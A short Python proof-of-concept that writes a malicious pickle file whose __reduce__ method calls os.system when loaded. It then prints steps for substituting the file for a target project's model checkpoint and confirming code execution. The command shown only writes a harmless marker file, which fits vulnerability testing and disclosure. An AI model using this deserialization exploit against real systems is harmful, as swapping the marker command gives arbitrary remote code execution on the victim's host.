#!/usr/bin/env python3
import os
import pickle


class Exploit:
    def __reduce__(self):
        return (os.system, ("echo POC_TRIGGERED > poc_rce_marker.txt",))


with open("malicious.pkl", "wb") as f:
    pickle.dump(Exploit(), f)

print("Created malicious.pkl")
print("Next step:")
print("1. Replace the target model/checkpoint input with malicious.pkl or wrap it in the expected format.")
print("2. Run the vulnerable code path in the target project.")
print("3. Confirm poc_rce_marker.txt was created on the host.")
